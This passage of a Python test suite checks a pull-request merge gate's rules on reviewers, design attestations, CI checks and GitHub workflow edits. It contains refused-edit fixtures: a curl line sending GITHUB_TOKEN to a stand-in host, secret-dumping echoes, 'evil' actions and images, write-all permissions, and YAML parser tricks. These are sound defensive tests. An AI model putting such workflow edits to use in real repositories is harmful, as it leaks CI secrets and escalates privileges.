    "steward/prmaintenance/proofs.py": "reads git objects and answers pass, fail or unknown; gate.py and evaluate.py say which proofs are needed",
    "steward/prmaintenance/receipts.py": "renders and finds receipts",
    "steward/prmaintenance/reconcile.py": "builds a replacement commit; it cannot merge",
    "steward/prmaintenance/roster.py": "describes what an environment can run",
    "steward/prmaintenance/state.py": "local diagnostics, by its own contract not authority",
}


def testWhatAFlooredModuleImportsIsFlooredOrReviewed():
    """The trust engine, authorization, Steward ceilings and executors are only as fixed as what they import."""
    tracked = subprocess.run(["git", "ls-files", "src/*.py"], cwd=ROOT, capture_output=True, text=True,
                             check=True).stdout.splitlines()
    floored = [f for f in tracked if absoluteFloorMatches(f)]
    for executor in ("prmaintenance/executor.py", "prmaintenance/gate.py", "issuehygiene/executor.py", "issuehygiene/pilotledger.py",
                     "issuehygiene/reconcile.py", "decisionrecords.py", "campaigns.py"):
        assert f"src/gaia_cli/steward/{executor}" in floored
    # Only the CLI's own command module reaches further, for the operator check it shares.
    used = {d.removeprefix("src/gaia_cli/"): f for f in floored for d in importsOf(f) if not absoluteFloorMatches(d)}
    assert {d: f for d, f in used.items() if d not in REVIEWEDASSAFE} == {}
    assert set(REVIEWEDASSAFE) - set(used) == set(), "no longer imported by a floored module: drop it"


@pytest.mark.parametrize("name", ["docs/meta/a.xht", "docs/meta/a.xml", "docs/reports/a.shtml", "docs/meta/a.pdf",
                                  "docs/meta/a.mp4", "docs/reports/x/a.wasm", "docs/agents/a.xht",
                                  "docs/agents/a.xml", "docs/agents/x/a.shtml"])
def testReportFoldersTakeOnlyKnownTypes(name):
    refuses(decide(snapshot(files=[name], comments=[*TWO, design(basis="generated")])), "outside profile")


# --- default floor and its exceptions -------------------------------------------------

def testDefaultFloorStillBindsWhereTheProfileHasNoException():
    refuses(decide(snapshot(files=CODE + ["Taskfile.yml"]), policy=variant(paths=["**"])), "one-shot floor")
    refuses(decide(snapshot(), policy=variant(floorExceptions=None)), "one-shot floor")


def testExceptionsHelpOnlyTheirOwnProfile():
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["profiles"]["curation-full-pipeline"]["paths"].append("src/**")
    loaded, _ = loadPolicy(policy)
    oneShot = loaded["oneShot"]
    assert profileFloorMatches("src/gaia_cli/graph.py", oneShot, oneShot["profiles"]["curation-full-pipeline"])
    assert not profileFloorMatches("src/gaia_cli/graph.py", oneShot, oneShot["profiles"]["steward-maintenance"])


@pytest.mark.parametrize("added,path", [
    ("DEV.md", "DEV.md"), ("docs/agents/**", "docs/agents/domain.md"), ("scripts/**", "scripts/exportGexf.py"),
    ("**/*.html", "docs/about.html")])
def testPolicyAddedFloorPathsCannotBeExcepted(added, path):
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["floorPaths"] = [added]
    snap = snapshot(files=["tests/test_graph.py", path], comments=[*TWO, design()])
    allows(decide(snap))
    refuses(decide(snap, policy=policy), "one-shot floor")


def testCaseVariantOfAnExceptedPathStaysFloored():
    refuses(decide(snapshot(files=["Src/gaia_cli/graph.py"])), "one-shot floor")


# --- profile shape --------------------------------------------------------------------

@pytest.mark.parametrize("key,value", [
    ("floorExceptions", "src/**"), ("floorExceptions", []), ("guardPaths", [1]), ("guardPaths", []),
    ("frontendPaths", {"a": 1}), ("workflowPaths", [""]), ("modifyOnlyPaths", "x"),
    ("conditionalChecks", {"paths": ["a"], "checks": ["b"]}), ("conditionalChecks", [{"paths": ["a"]}]),
    ("conditionalChecks", [{"paths": [], "checks": ["b"]}]), ("conditionalChecks", [{"paths": ["a"], "checks": ["b"], "if": 1}]),
    ("requireAllChecksComplete", "yes"), ("requireIndependentReview", False),
    ("guardPath", ["scripts/**"]), ("waiveReview", True),
])
def testUnknownOrMalformedProfileKeysFailClosed(key, value):
    policy = variant(**{key: value})
    assert loadPolicy(policy)[0] is None
    refuses(decide(snapshot(), policy=policy), "steward-maintenance")


# --- guard paths ------------------------------------------------------------------------

GUARDED = ["scripts/validate.py", "scripts/exportGexf.py", "scripts/generateSitemap.py", "scripts/deep/er/tool.sh",
           "src/gaia_cli/steward/sensors.py", "src/gaia_cli/windowsLinks.py", "src/gaia_cli/__init__.py",
           "tests/conftest.py", "tests/helpers.py", "tests/upstream/yaml.py", "tests/yaml/__init__.py", "tests/x/Test_a.py",
           "tests/steward/test_sensors.py", "tests/test_authz.py", "tests/test_trust_magnitude.py",
           ".agents/skills/gaia-steward-full/SKILL.md", "founder/steward/routines/heartbeat.md",
           "founder/steward/README.md", "registry/named/mattpocock/grill-me.md", "scripts/lint/ruff-baseline.json"]


@pytest.mark.parametrize("path", GUARDED)
def testGuardPathNeedsTwoReviewers(path):
    files = CODE + [path]
    refuses(decide(snapshot(files=files)), "only 1 of 2 independent reviewers")
    receipt = allows(decide(snapshot(files=files, comments=[review(), review("reviewer-2", at="2026-12-22T03:00:00Z")])))
    assert receipt["reviewers"] == ["reviewer-1", "reviewer-2"] and receipt["guardPaths"] == [path]


@pytest.mark.parametrize("second", [
    review("REVIEWER-1", at="2026-12-22T03:00:00Z"),  # the same reviewer in another case
    review("executor-1"), review("Executor-1"),  # the executor
    review("reviewer-2", head=OLDHEAD),  # a review of an older head
    review("reviewer-2", author="outsider"),  # no write permission
])
def testSecondGuardReviewMustBeAnotherPersonOnThisHead(second):
    refuses(decide(snapshot(files=CODE + [GUARDED[0]], comments=[review(), second])), "only 1 of 2")


def testAddingOrRenamingCodeIsGuardCodeToo():
    for status in ("added", "renamed", "removed", None):
        refuses(decide(snapshot(files=["scripts/yaml.py"], statuses={"scripts/yaml.py": status})), "only 1 of 2")


def testAnOrdinaryTestModuleNeedsOneReviewer():
    for status in ("added", "modified", "removed"):
        allows(decide(snapshot(files=["tests/deep/test_new.py"], statuses={"tests/deep/test_new.py": status})))


def testGuardMatchingIgnoresCase():
    policy = variant(guardPaths=["DOCS/agents/domain.MD"])
    refuses(decide(snapshot(files=["docs/agents/domain.md"]), policy=policy), "only 1 of 2")


def testEachReviewersNewestVerdictCounts():
    files = CODE + [GUARDED[0]]
    objection = review("reviewer-3", "changes", at="2026-12-22T01:00:00Z")
    comments = [review(), review("reviewer-2"), objection]
    refuses(decide(snapshot(files=files, comments=comments)), "by reviewer-3 requests changes")
    # The objection holds for an unguarded diff too, and only its author can withdraw it.
    refuses(decide(snapshot(comments=[objection, review()])), "by reviewer-3 requests changes")
    allows(decide(snapshot(files=files, comments=comments + [review("Reviewer-3", at="2026-12-22T05:00:00Z")])))
    refuses(decide(snapshot(comments=[review(), review(verdict="changes")])), "requests changes")  # same instant


def testEditedOrSelfPostedReviewBlocks():
    edited = review("reviewer-2", updated="2026-12-22T09:00:00Z")
    refuses(decide(snapshot(files=CODE + [GUARDED[0]], comments=[review(), edited])), "was edited")
    snap = snapshot(comments=[review(author="writer")], pullRequest={"author": "writer"})
    refuses(decide(snap), "posted by the pull request's author")
    refuses(decide(snapshot(comments=[review("executor-1")])), "self-review")
    refuses(decide(snapshot(comments=[])), "stale or missing review")


# --- design attestation ---------------------------------------------------------------------

FRONTEND = ["docs/js/atlas-core.js", "docs/meta/2026-10-YGGDRASIL-IV/data.frag", "docs/badges/index.html",
            "docs/samples/nav.html", "scripts/generateOgCards.py", "scripts/atlas/prerender.mjs",
            "scripts/build_docs.py", "scripts/injectJsonLd.py", "scripts/contentEngine/templates/report.html.j2",
            "src/gaia_cli/graph.py", "src/gaia_cli/tui/tokens.py", "src/gaia_cli/formatting.py"]


@pytest.mark.parametrize("path", FRONTEND)
def testFrontendSourceNeedsADesignAttestation(path):
    refuses(decide(snapshot(files=[path], comments=TWO)), "no design attestation")
    receipt = allows(decide(snapshot(files=[path], comments=[*TWO, design(basis="equivalent,accessibility")])))
    assert receipt["design"] == {"verdict": "none", "basis": ["equivalent", "accessibility"], "reviewer": "designer-1"}
    assert receipt["frontendPaths"] == [path]


@pytest.mark.parametrize("comment,fragment", [
    (design("executor-1"), "executor's own"), (design("EXECUTOR-1"), "executor's own"),
    (design(head=OLDHEAD), "no design attestation"), (design(author="outsider"), "no design attestation"),
    (design(updated="2026-12-22T09:00:00Z"), "was edited"),
    (design(basis=None), "basis must be"), (design(basis="looks-fine"), "basis must be"),
    (design(basis="equivalent,"), "basis must be"), (design(basis="factual,factual"), "basis must be"),
    (design(basis="equivalent,taste"), "basis must be"),
    (design(verdict="design"), "carries a design decision"), (design(verdict="design", basis=None), "carries a design decision"),
])
def testDesignAttestationRules(comment, fragment):
    refuses(decide(snapshot(files=[FRONTEND[0]], comments=[review(), comment])), fragment)


def testADesignVerdictBlocksUntilItsAuthorWithdrawsIt():
    comments = [review(), design(verdict="design"), design("designer-2", at="2026-12-22T04:00:00Z")]
    refuses(decide(snapshot(files=[FRONTEND[0]], comments=comments)), "carries a design decision")
    # Also when the gate itself saw no frontend file: the attester did.
    refuses(decide(snapshot(comments=[review(), design(verdict="design")])), "carries a design decision")
    allows(decide(snapshot(files=[FRONTEND[0]], comments=comments + [design(at="2026-12-22T05:00:00Z")])))


def testAttestationByAPullRequestAuthorWhoIsNotAdminBlocks():
    snap = snapshot(files=[FRONTEND[0]], comments=[review(), design(author="writer")], pullRequest={"author": "writer"})
    refuses(decide(snap), "design marker was posted by the pull request's author")


def testFrontendFileOutsideFrontendPathsRefuses():
    policy = variant(frontendPaths=["docs/samples/*.html"])
    refuses(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[review(), design()]), policy=policy),
            "neither whole-file generated nor region-guarded")
    refuses(decide(snapshot(files=["docs/meta/x.mjs"], comments=[review(), design()])),
            "neither whole-file generated nor region-guarded")


PAGE = ("<html>\n<main data-snapshot=\"2026-12-02\">\n<p class=plate>Intro</p>\n<!-- gaia:atlas-start -->\n318\n"
        "<!-- gaia:atlas-end -->\n</html>\n")


@pytest.mark.parametrize("path", [
    "docs/index.html", "docs/about.html", "docs/named/index.html", "docs/trust/index.html", "docs/reports/2026-50/index.html",
    "docs/u/mattpocock/index.html", "docs/graph/gaia.svg"])
def testEveryPageNeedsAnAttestationGeneratedOrNot(path):
    """A docs-only diff does not run the check that compares a region with its generator."""
    payloads = [PAGE.replace("318", "321"), PAGE.replace("318", "<div style=position:fixed;inset:0>318</div>"),
                PAGE.replace("Intro", "An intro")]
    for head in payloads:
        contents = {path: {"base": PAGE, "head": head}}
        refuses(decide(snapshot(files=[path], contents=contents)), "no design attestation")
        receipt = allows(decide(snapshot(files=[path], contents=contents, comments=[review(), design(basis="generated")])))
        assert receipt["frontendPaths"] == [path]


def testCurationStillRegeneratesPagesWithoutAnAttestation():
    from tests.test_oneshot_merge_gate import PAGE as page, decide as curationDecide, pageSnap
    assert curationDecide(pageSnap("docs/index.html", page.replace("318", "321"))).authorized


def testReadmeStaysRegionOnly():
    base = "Intro\n<!-- gaia:registry-start -->\n1\n<!-- gaia:registry-end -->\n"
    allows(decide(snapshot(files=["README.md"], contents={"README.md": {"base": base, "head": base.replace("1", "2")}})))
    snap = snapshot(files=["README.md"], contents={"README.md": {"base": base, "head": base.replace("Intro", "New")}},
                    comments=[review(), design()])
    refuses(decide(snap), "outside its generated regions")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testNewOrMovedPagesNeedAGeneratedBasisAndSectionPagesAreFounderGated(status):
    post = "docs/meta/reports/2026-12-22-steward-campaign.html"
    refuses(decide(snapshot(files=[post], statuses={post: status}, comments=[review(), design()])),
            "added, removed or renamed page")
    allows(decide(snapshot(files=[post], statuses={post: status}, comments=[review(), design(basis="generated,factual")])))
    for page in ("docs/new-section/index.html", "docs/landing.html"):
        refuses(decide(snapshot(files=[page], statuses={page: status}, comments=[review(), design(basis="generated")])),
                "may only modify existing files")


def testMovedPageSourceCountsAsAMovedPage():
    snap = snapshot(files=["docs/samples/new.html"], previous=["docs/samples/nav.html"],
                    statuses={"docs/samples/new.html": "renamed"}, comments=[review(), design()])
    refuses(decide(snap), "added, removed or renamed page")


NOTPAGEWRITERS = {
    "scripts/check_html_sinks.py": "reads pages", "scripts/check_hex_colors.py": "reads pages",
    "scripts/pr_merge_authorization.py": "absolute floor", "scripts/pr_guards.py": "reads pages",
    "scripts/validate_redaction.py": "reads pages", "scripts/lexicon/check-lexicon.ts": "reads pages",
    "scripts/badge_reconcile.py": "reads badge links in other repositories",
    "scripts/plan_badge_provisioning.py": "writes README snippets for other repositories",
    "scripts/ev_stats_patch.py": "evidence/ page, outside the profile",
    "scripts/generateRealSkills.py": "registry/ page, outside the profile",
    "scripts/inspectTrustMagnitude.py": "local report", "scripts/inspect_skill.html": "local report",
    "scripts/leaderboard.html": "local report", "scripts/steward_collect_browser_render.js": "reads rendered pages",
    "scripts/publication_context.py": "path names", "scripts/review_meta_close.py": "path names",
    "src/gaia_cli/impl.py": "local tree.html for the user", "src/gaia_cli/commands/graph_cmd.py": "path names",
}


def testEveryPageWriterIsAFrontendPath():
    """A new HTML or SVG writer must be listed, or be named above with the reason it is not one."""
    markup = r"<svg|<html|<!doctype html|<style|<section|write_text\(.*html|\.html\.j2"
    found = subprocess.run(["git", "grep", "-lIiE", markup, "--", "scripts", "src"], cwd=ROOT, capture_output=True, text=True,
                           check=True).stdout.splitlines()
    unlisted = [f for f in found if not pathMatches(f, PROFILE["frontendPaths"]) and not absoluteFloorMatches(f)
                and f not in NOTPAGEWRITERS and "/steward/" not in f]
    assert unlisted == []


# --- campaign records ---------------------------------------------------------------------------

OWN = "founder/reports/steward-2026-12/"
HISTORY = [
    "founder/handovers/2026-11-november-closeout/CAMPAIGN.md", "founder/reports/upstream-backlog-2026-11/CAMPAIGN.md",
    "founder/handovers/archive/YGGDRASIL_II_RATIFICATION_2026-07-07.md", "founder/reports/arbor-dependency-2026-11-29/DECISIONS.md",
    "founder/reports/yggdrasil-iv-october-2026/adjudication/approvals.json",
    "founder/handovers/2026-11-27-issue-2175-merge-authorization.md",
    "founder/reports/steward-campaign-2026-11-05/OPEN_DECISIONS_LOCK_2026-11-08.md",
    "founder/handovers/2026-09-01-issue-1644-agent-playbooks.md"]


@pytest.mark.parametrize("path", HISTORY)
@pytest.mark.parametrize("status", ["modified", "removed", "renamed", "changed", None])
def testAnExistingCampaignRecordNeverChanges(path, status):
    assert (ROOT / path).is_file()
    refuses(decide(snapshot(files=[path], comments=TWO, statuses={path: status})), "existing campaign record")


def testTheRunsOwnFolderIsOpen():
    for status in ("added", "modified", "removed"):
        allows(decide(snapshot(files=[OWN + "RUN.md"], statuses={OWN + "RUN.md": status})))
    refuses(decide(snapshot(files=[OWN + "FOUNDER_RULING.md"])), "only 1 of 2")
    allows(decide(snapshot(files=[OWN + "new.md"], previous=[OWN + "old.md"], statuses={OWN + "new.md": "renamed"})))
    moved = snapshot(files=[OWN + "taken.md"], previous=[HISTORY[0]], comments=TWO, statuses={OWN + "taken.md": "renamed"})
    refuses(decide(moved), "existing campaign record")
    for near in ("founder/reports/steward-2026-12-b/RUN.md", "founder/reports/Steward-2026-12/RUN.md",
                 "founder/handovers/steward-2026-12/RUN.md", "founder/reports/steward-2026-12.md"):
        refuses(decide(snapshot(files=[near], comments=TWO)), "existing campaign record")


@pytest.mark.parametrize("campaign", [None, "", "..", "*", "steward-2026-12/..", "a/b", "Steward", 7, ["steward-2026-12"]])
def testAGrantWithoutAPlainCampaignSlugOpensNoFolder(campaign):
    grant = {k: v for k, v in GRANT.items() if k != "campaign"} | ({"campaign": campaign} if campaign is not None else {})
    snap = snapshot(files=[OWN + "RUN.md"])
    snap["grantIssue"]["comments"][0]["body"] = "```gaia-oneshot-grant\n" + json.dumps(grant) + "\n```"
    refuses(decide(snap), "names no campaign")


def testAGrantThatDoesNotVerifyOpensNoFolder():
    snap = snapshot(files=[OWN + "RUN.md"])
    snap["grantIssue"]["comments"][0]["updatedAt"] = "2026-12-22T09:00:00Z"
    refuses(decide(snap), "names no campaign")


@pytest.mark.parametrize("name", [
    "FOUNDER_RULING_2026-12-22.md", "Founder Choices.json", "RATIFICATION.md", "DECISIONS.md", "approvals.json",
    "EDIT_AUTHORIZATION.json", "authority.md", "OPEN_DECISIONS_LOCK.md", "locked-items.md", "directives.md"])
def testANewRecordNamedLikeADecisionNeedsTwoReviewers(name):
    for folder in ("founder/reports/x/", "founder/handovers/"):
        path = folder + name
        refuses(decide(snapshot(files=[path], statuses={path: "added"})), "only 1 of 2")
        allows(decide(snapshot(files=[path], statuses={path: "added"}, comments=TWO)))


def testAnOrdinaryNewRecordNeedsOneReviewer():
    for path in ("founder/reports/x/RUN.md", "founder/handovers/2026-12-22-clock-blockers.md"):
        allows(decide(snapshot(files=[path], statuses={path: "added"})))


def testSessionMemoryIsOnlyEverModified():
    allows(decide(snapshot(files=["founder/MEMORY.md"])))
    for status in ("removed", "added", "renamed"):
        refuses(decide(snapshot(files=["founder/MEMORY.md"], comments=TWO, statuses={"founder/MEMORY.md": status})),
                "may only modify existing files")


# --- named records ---------------------------------------------------------------------------

RECORD = "registry/named/mattpocock/grill-me.md"


@pytest.mark.parametrize("status", ["added", "removed", "renamed", "changed", None])
def testNamedRecordsMayOnlyBeModified(status):
    allows(decide(snapshot(files=[RECORD], comments=TWO)))
    refuses(decide(snapshot(files=[RECORD], comments=TWO, statuses={RECORD: status})), "may only modify existing files")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testMirrorMayOnlyBeModified(status):
    refuses(decide(snapshot(files=[MIRROR], comments=TWO, statuses={MIRROR: status})), "may only modify existing files")


def testRenamedRecordAndMissingStatusesRefuse():
    other = "registry/named/mattpocock/grilled.md"
    snap = snapshot(files=[other], previous=[RECORD], comments=TWO)  # even if the new side claims "modified"
    refuses(decide(snap), "may only modify existing files")
    refuses(decide(snapshot(files=[RECORD], comments=TWO, fileStatuses=None)), "may only modify existing files")


# --- checks -----------------------------------------------------------------------------------

@pytest.mark.parametrize("name", PYTHONCHECKS)
def testConditionalCheckMustBeGreenWhenTheDiffCouldAffectIt(name):
    others = [run(n) for n in ALLCHECKS if n != name]

    def judged(checks, **kw):
        return decide(snapshot(files=["src/gaia_cli/windowsLinks.py"], comments=TWO, checks=checks), **kw)

    refuses(judged(others), name)  # never ran
    refuses(judged(others + [run(name, app=999)]), name)  # not GitHub Actions
    refuses(judged(others + [run(name, "skipped")]), name)
    refuses(judged(others + [run(name, at="1"), run(name, "cancelled", at="2")]), name)
    allows(judged(others, final=False))
    allows(judged(others + [run(name)]))


def testConditionalChecksFollowThePaths():
    docs = [run(n) for n in PROFILE["requiredChecks"]] + [run(PYTHONCHECKS[2])]
    receipt = allows(decide(snapshot(files=["docs/agents/domain.md"], checks=docs)))
    assert receipt["conditionalChecks"] == [PYTHONCHECKS[2]]
    refuses(decide(snapshot(files=["docs/agents/domain.md", "tests/test_graph.py"], checks=docs)), PYTHONCHECKS[0])


@pytest.mark.parametrize("extra,fragment", [
    (run("Docs Cohesion", None, "in_progress"), "not complete on the head SHA: Docs Cohesion"),
    (run("Docs Cohesion", None, "queued", at=None, app=999), "not complete on the head SHA: Docs Cohesion"),
    (run("Docs Cohesion", None, None), "not complete"), (run("Docs Cohesion", "failure"), "checks failed"),
])
def testEveryCheckOnTheHeadMustFinish(extra, fragment):
    checks = [run(n) for n in ALLCHECKS]
    refuses(decide(snapshot(checks=checks + [extra])), fragment)
    allows(decide(snapshot(checks=checks + [run("Auto-merge if eligible", None, "in_progress")])))


def testConditionalChecksAreRealJobsWhoseFiltersCoverTheirPaths():
    """A misspelled name would refuse every landing; an uncovered path would wait forever."""
    import fnmatch
    jobs = {}
    for path in WORKFLOWS.glob("*.yml"):
        doc = yaml.load(path.read_text(encoding="utf-8"), Loader=yaml.BaseLoader)
        on = doc["on"] if isinstance(doc["on"], dict) else {}
        for job in doc["jobs"].values():
            jobs.setdefault(job.get("name"), []).append((path.name, on.get("pull_request", False)))
    for name in PROFILE["requiredChecks"]:
        assert name in jobs, name
    for entry in PROFILE["conditionalChecks"]:
        for name in entry["checks"]:
            [(_, trigger)] = jobs[name]
            assert trigger is not False, name
            filters = trigger.get("paths") if isinstance(trigger, dict) else None
            for pattern in entry["paths"]:
                sample = pattern.replace("**/", "a/").replace("**", "a/b.py").replace("*", "x")
                if filters is None:
                    continue
                assert any(fnmatch.fnmatchcase(sample, f.replace("**/", "*").replace("**", "*")) for f in filters), (name, pattern)


# --- workflow files -----------------------------------------------------------------------------

WF = ".github/workflows/sdk-tests.yml"
SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
# A read-only workflow: no write permission, no secret but the repository's own token.
PLAIN = """name: Nightly
on:
  schedule:
    - cron: '7 3 * * *'
permissions:
  contents: read
jobs:
  sweep:
    name: Nightly sweep
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      # check out
      - name: Checkout
        uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Sweep
        if: ${{ github.event_name == 'schedule' }}
        env:
          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
        run: |
          set -e
          python sweep.py
"""


def workflow(head, base=PLAIN, path=WF, status="modified", **kw):
    contents = {path: {"base": base, "head": head}}
    return decide(snapshot(files=[path], comments=TWO, contents=contents, statuses={path: status}, **kw))


def swapped(old, new, base=PLAIN):
    assert base.count(old) >= 1, old
    return base.replace(old, new, 1)


def testThePlainFixtureIsReadOnly():
    assert not gate.holdsPrivilege(WorkflowReader(PLAIN).read())


@pytest.mark.parametrize("head", [
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n"),
    swapped("python sweep.py", "python sweep.py --all\n          python report.py"),
    swapped("ubuntu-latest", "ubuntu-24.04"),
    swapped("      # check out\n", ""),
    swapped("      - name: Sweep\n", "      - name: Prepare\n        run: mkdir -p out\n      - name: Sweep\n"),
])
def testOrdinaryWorkflowRepairsPass(head):
    receipt = allows(workflow(head))
    assert receipt["guardPaths"] == [WF] and "Workflow Hygiene Gate" in receipt["conditionalChecks"]


def testWorkflowEditNeedsTwoReviewers():
    head = swapped("python sweep.py", "python sweep.py --all")
    refuses(decide(snapshot(files=[WF], contents={WF: {"base": PLAIN, "head": head}})), "only 1 of 2")


PRIVILEGE = [
    # permissions, block and flow style, added, removed, commented out, moved
    swapped("permissions:\n  contents: read\njobs", "permissions:\n  contents: write\njobs"),
    swapped("permissions:\n  contents: read\njobs", "permissions: write-all\njobs"),
    swapped("permissions:\n  contents: read\njobs", "permissions: {contents: write}\njobs"),
    swapped("permissions:\n  contents: read\njobs", "# permissions:\n#   contents: read\njobs"),
    swapped("permissions:\n  contents: read\njobs", "jobs"),
    swapped("      contents: read\n    steps", "      contents: read\n      id-token: write\n    steps"),
    swapped("    permissions:\n      contents: read\n", ""),
    # secrets and tokens
    swapped("GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}", "GH_TOKEN: ${{ secrets.RELEASE_PAT }}"),
    swapped("GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}", "GH_TOKEN: ${{ SECRETS['RELEASE_PAT'] }}"),
    swapped("        run: |\n", "        run: |\n          echo ${{ toJSON(github) }}\n"),
    swapped("        run: |\n", "        run: |\n          echo ${{ join(github.*) }}\n"),
    swapped("        run: |\n", "        run: |\n          echo ${{ github['token'] }}\n"),
    swapped("        run: |\n", "        run: |\n          curl -d \"$GITHUB_TOKEN\" https://x.example\n"),
    swapped("persist-credentials: false", "persist-credentials: true"),
    swapped("        with:\n          persist-credentials: false\n", ""),
    # triggers, environments, runners
    swapped("on:\n  schedule:", "on:\n  push:\n  schedule:"),
    swapped("    - cron: '7 3 * * *'", "    - cron: '* * * * *'"),
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    environment: production\n"),
    swapped("runs-on: ubuntu-latest", "runs-on: [self-hosted, linux]"),
    swapped("runs-on: ubuntu-latest", "runs-on: ubuntu-latest\n    container: evil/image"),
    # actions
    swapped("actions/checkout@v4", "evil/checkout@v4"), swapped("actions/checkout@v4", f"evil/checkout@{SHA}"),
    swapped("actions/checkout@v4", f"actions/checkout@{SHA}"),  # a pin nobody can check from here
    # conditions
    swapped("${{ github.event_name == 'schedule' }}", "always()"),
    swapped("        if: ${{ github.event_name == 'schedule' }}\n", ""),
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    if: false\n"),
    swapped("actions/checkout@v4", "actions/checkout@v5"), swapped("actions/checkout@v4", f"actions/checkout@{SHA[:39]}"),
    swapped("      - name: Sweep\n", "      - uses: evil/action@v1\n      - name: Sweep\n"),
    # a job that would answer for a check the gate relies on, or hide from it
    swapped("Nightly sweep", "Schema + DAG + Integrity Checks"), swapped("Nightly sweep", "Auto-merge if eligible"),
    swapped("Nightly sweep", "Schema + ${{ 'DAG' }} + Integrity Checks"),
    swapped("Nightly sweep", "PR guards"),  # with a matrix it would report "PR guards (vocabulary, ...)"
    swapped("name: Nightly sweep", ">-\n      Schema + DAG\n      + Integrity Checks").replace("    >-", "    name: >-"),
    PLAIN + "  spoof:\n    name: \"Test, Build, and Smoke Test\"\n    runs-on: ubuntu-latest\n    steps:\n      - run: 'true'\n",
]


@pytest.mark.parametrize("head", PRIVILEGE)
def testWorkflowPrivilegeChangesRefuse(head):
    refuses(workflow(head), "founder gate")


UNREADABLE = [
    swapped("  contents: read\njobs", "\tcontents: write\njobs"),  # tab indentation
    swapped("permissions:\n", "\"permissions\":\n"), swapped("permissions:\n", "? permissions\n:\n"),
    swapped("permissions:\n", "permissions :\n"), swapped("permissions:\n", "permissions: &p\n"),
    swapped("    permissions:\n      contents: read\n", "    permissions: *p\n"),
    swapped("    permissions:\n      contents: read\n", "    <<: *p\n"),
    swapped("Nightly sweep", "\"Schema \\x2b DAG\""), swapped("Nightly sweep", "Schema + DAG\n      + Integrity Checks"),
    PLAIN + "permissions: write-all\n", PLAIN + "Permissions: write-all\n",  # last duplicate wins
    PLAIN + "---\non: push\n", swapped("contents: read", "!!str write"),
    swapped("jobs:", "jobs: # \u2028permissions: write-all"),  # a line break only some parsers see
    swapped("contents: read\njobs", "contents: read\t# x\njobs"), swapped("run: |\n", "run: |\n         \t\n"),
    swapped("  schedule:\n", "  push:\n    branches: [main, - x]\n  schedule:\n"),
    swapped("  schedule:\n", "  push:\n    branches: [main, *a]\n  schedule:\n"),
    swapped("        run: |\n", "        run: |2\n"), swapped("name: Nightly\n", "{name: Nightly}\n"), "", "just text",
]


@pytest.mark.parametrize("head", UNREADABLE)
def testWorkflowYamlTheGateCannotReadRefuses(head):
    refuses(workflow(head), "does not read")
    refuses(workflow(PLAIN, base=head), "does not read")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testWorkflowFilesAreOnlyEverModified(status):
    refuses(workflow(swapped("sweep.py", "s.py"), status=status), "may only be modified")


def testWorkflowWithoutContentsOrWithoutAChangeRefuses():
    refuses(decide(snapshot(files=[WF], comments=TWO)), "contents are unavailable")
    for pair in ({"base": PLAIN}, {"head": PLAIN}, {"base": None, "head": PLAIN}):
        refuses(decide(snapshot(files=[WF], comments=TWO, contents={WF: pair})), "contents are unavailable")
    refuses(workflow(PLAIN), "identical contents")
    snap = snapshot(files=[WF], previous=[".github/workflows/old.yml"], comments=TWO,
                    contents={WF: {"base": PLAIN, "head": swapped("sweep.py", "s.py")}})
    refuses(decide(snap), ".github/workflows/old.yml: a workflow file may only be modified")


def testWorkflowOutsideWorkflowPathsRefusesWhateverElseThePolicyAllows():
    policy = variant(workflowPaths=None)
    snap = snapshot(files=[WF], comments=TWO, contents={WF: {"base": PLAIN, "head": swapped("sweep.py", "s.py")}})
    refuses(decide(snap, policy=policy), "outside the profile's workflowPaths")


TIMEOUT = swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n")
PRIVILEGEDBASES = [
    (".github/workflows/publish-pypi.yml", PLAIN), (".github/workflows/auto-merge-small-prs.yml", PLAIN),
    (WF, swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on: [push, pull_request_target]\n")),
    (WF, swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on:\n  workflow_run:\n    workflows: [Nightly]\n")),
    (WF, swapped("Nightly sweep", "Schema + DAG + Integrity Checks")),
    (WF, swapped("Nightly sweep", "'Test, Build, and Smoke Test'")),
    # a write permission at workflow or job level, or a secret of its own
    (WF, swapped("permissions:\n  contents: read\njobs", "permissions:\n  contents: read\n  issues: write\njobs")),
    (WF, swapped("permissions:\n  contents: read\njobs", "permissions: write-all\njobs")),
    (WF, swapped("      contents: read\n    steps", "      contents: read\n      actions: 'write'\n    steps")),
    (WF, swapped("secrets.GITHUB_TOKEN", "secrets.TYPESAFE_API_KEY")),
    (WF, swapped("secrets.GITHUB_TOKEN", "secrets.GITHUB_TOKEN || secrets['PAT']")),
    (WF, swapped("secrets.GITHUB_TOKEN", "secrets.GITHUB_TOKEN_ADMIN")),
    # no permissions stated anywhere: the repository's default applies, whatever it is
    (WF, swapped("permissions:\n  contents: read\njobs", "jobs").replace("    permissions:\n      contents: read\n", "")),
]


@pytest.mark.parametrize("path,base", PRIVILEGEDBASES)
def testGateDefiningAndPrivilegedWorkflowsOnlyGainTimeouts(path, base):
    runsOn = "    runs-on: ubuntu-latest\n"
    allows(workflow(swapped(runsOn, runsOn + "    timeout-minutes: 20\n", base), base=base, path=path))
    allows(workflow(swapped("      - name: Sweep\n", "      - name: Sweep\n        timeout-minutes: 5\n", base), base=base, path=path))
    for head in (
        swapped("python sweep.py", "python sweep.py --all", base),
        swapped("actions/checkout@v4", f"actions/checkout@{SHA}", base),
        swapped("      # check out\n", "", base),
        swapped(runsOn, runsOn + "    timeout-minutes: 0\n", base), swapped(runsOn, runsOn + "    timeout-minutes: 361\n", base),
        swapped(runsOn, runsOn + "    timeout-minutes: ${{ 5 }}\n", base),
